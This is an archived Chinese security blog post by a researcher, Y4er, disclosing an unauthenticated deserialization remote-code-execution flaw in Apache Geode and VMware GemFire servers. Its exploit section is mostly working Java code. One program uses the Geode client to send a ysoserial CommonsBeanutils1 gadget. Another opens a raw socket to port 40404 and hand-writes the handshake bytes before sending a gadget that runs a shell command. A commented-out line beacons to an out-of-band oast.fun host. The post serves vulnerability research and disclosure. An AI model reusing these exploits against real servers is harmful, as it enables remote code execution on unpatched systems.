---
title: Apache Geode/VMware GemFire Deserialize RCE | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/apache-geode-vmware-gemfire-deserialize-rce
published_at: '2023-02-17'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- RCE
- geode
- gemfire
- 反序列化
summary: Introduction 该漏洞是我在挖掘VMware vROPS产品中发现的反序列化漏洞，但是在VMware vROPS产品中并不能直接利用，因为该产品开启了ssl并且开启了双向认证，必须有ssl的证书才可以反序列化。这里先记录一下未开启ssl的反序列化RCE。
license: 版权归原作者所有
content_hash: sha256:9d32a8dc6540499538f8ff35d27c170dd5d48fb0ca79732d8c537187febe5987
---

> **原文标题**：Apache Geode/VMware GemFire Deserialize RCE | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/apache-geode-vmware-gemfire-deserialize-rce>
> **发布日期**：2023-02-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# Apache Geode/VMware GemFire Deserialize RCE

Introduction 该漏洞是我在挖掘VMware vROPS产品中发现的反序列化漏洞，但是在VMware vROPS产品中并不能直接利用，因为该产品开启了ssl并且开启了双向认证，必须有ssl的证书才可以反序列化。这里先记录一下未开启ssl的反序列化RCE。

Y4er2023年2月17日更新于 2023年12月8日2 分钟阅读

[#RCE](/tags/RCE/)[#geode](/tags/geode/)[#gemfire](/tags/gemfire/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)

文章目录

[Introduction](#introduction)[Vulnerability description](#vulnerability-description)[Test environment](#test-environment)[Environment build](#environment-build)[exploit](#exploit)

官方在文档上加了提示 <https://docs.vmware.com/en/VMware-GemFire/10.0/gf/managing-security-hardening-guide.html> 公开此漏洞

## Introduction

该漏洞是我在挖掘VMware vROPS产品中发现的反序列化漏洞，但是在VMware vROPS产品中并不能直接利用，因为该产品开启了ssl并且开启了双向认证，必须有ssl的证书才可以反序列化。这里先记录一下未开启ssl的反序列化RCE。

## Vulnerability description

Unauthorized deserialization exists in gemfire, and attackers can construct malicious deserialized data to execute code on the target machine.

## Test environment

vmware-gemfire-9.15.2.tar.gz from <https://network.tanzu.vmware.com/products/pivotal-gemfire/>

or [apache geode from github](https://github.com/apache/geode/releases/download/rel%2Fv1.15.1/apache-geode-1.15.1.tgz)

## Environment build

```
.\gfsh.bat
start locator --name=locator1
start server --name=server1
```

locator port 10334 server port 40404

![image.png](./images/01.webp)

## exploit

Import ysoserial-all.jar in dependencies

```java
import com.vmware.vcops.platform.api.PlatformException;
import org.apache.geode.cache.Region;
import org.apache.geode.cache.client.ClientCache;
import org.apache.geode.cache.client.ClientCacheFactory;
import org.apache.geode.cache.client.ClientRegionShortcut;
import ysoserial.payloads.CommonsBeanutils1;

public class Main {
     public static void main(String[] args) throws Exception, PlatformException {
         ClientCache cache = new ClientCacheFactory().addPoolLocator("127.0.0.1", 10334).set("log-level", "NONE").create();
         Region<Object, Object> region = cache.createClientRegionFactory(ClientRegionShortcut.PROXY).create("example");
         Object object = new CommonsBeanutils1().getObject("notepad");
         region. put(object, object);
     }
}
```

The malicious deserialized object “object” will be deserialized when sent to the server with port 40404, thus executing the notepad command.

![image.png](./images/02.webp)

or use this port send serialize data to port 40404

```java
import ysoserial.Serializer;
import ysoserial.payloads.CommonsBeanutils1;

import java.io.DataOutputStream;
import java.io.OutputStream;
import java.io.Serializable;
import java.net.Socket;

public class SocketTest {
    public static void main(String[] args) throws Exception {
        String host = "192.168.1.166";
        Socket client = new Socket(host, 40404);

        OutputStream outputStream = client.getOutputStream();
        // CommunicationMode 0x64=100=ClientToServer
        outputStream.write(0x64);

        // version 255 0 150
        outputStream.write(0xff);
        outputStream.write(0x0);
        outputStream.write(0x96);

        // valRead REPLY_OK
        outputStream.write(0x3b);

        DataOutputStream dataOutputStream = new DataOutputStream(outputStream);
        // timeout
        dataOutputStream.writeInt(10000);
        // DSCODE SERIALIZABLE
        dataOutputStream.write(0x2c);

        Serializable notepad = (Serializable) new CommonsBeanutils1().getObject("touch /tmp/fuck" + System.currentTimeMillis());
//        Serializable notepad = (Serializable) new URLDNS().getObject("http://" + System.currentTimeMillis() +"."+host+ ".cfj4rxv2vtc0000y0xngg83ncqhyyyyyb.oast.fun");
        dataOutputStream.write(Serializer.serialize(notepad));

        dataOutputStream.flush();
        dataOutputStream.close();
        outputStream.flush();
        outputStream.close();
        client.close();
    }
}
```

文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。

[← 上一篇**DongTai IAST 实现分析**](/posts/dongtai-iast/)

[下一篇 →**GoAnywhere 未授权反序列化RCE**](/posts/goanywhere-preauth-rce/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年4月12日4 分钟阅读

## [VMware vROPS 文件读取到反序列化RCE](/posts/vmware-vrops-fileread-to-rce/)

配置调试 修改/opt/vmware/etc/vmware-vcops-firewall.conf配置文件，修改加上自己的端口然后vmware-vcops-firewall restart开防火墙。

[#vROPS](/tags/vROPS/)[#RCE](/tags/RCE/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)[#Java](/tags/Java/)

[→](/posts/vmware-vrops-fileread-to-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年2月6日1 分钟阅读

## [GoAnywhere 未授权反序列化RCE](/posts/goanywhere-preauth-rce/)

文章围绕《GoAnywhere 未授权反序列化RCE》展开，主要梳理复现、原理等内容。

[#RCE](/tags/RCE/)[#goanywhere](/tags/goanywhere/)[#deserialize](/tags/deserialize/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)

[→](/posts/goanywhere-preauth-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2020年3月29日7 分钟阅读

## [CVE-2020-7961 Liferay Portal 反序列化RCE分析](/posts/cve-2020-7961-liferay-portal-rce/)

漏洞概述 2020/3/24日，陈师傅在推特上转发了一篇文章，在该文中Code White 公开了 Liferay Portal JSON反序列化RCE漏洞，攻击者可以发送payload到服务器造成远程代码执行，本文是对其的分析。

[#CVE](/tags/CVE/)[#RCE](/tags/RCE/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)

[→](/posts/cve-2020-7961-liferay-portal-rce/)
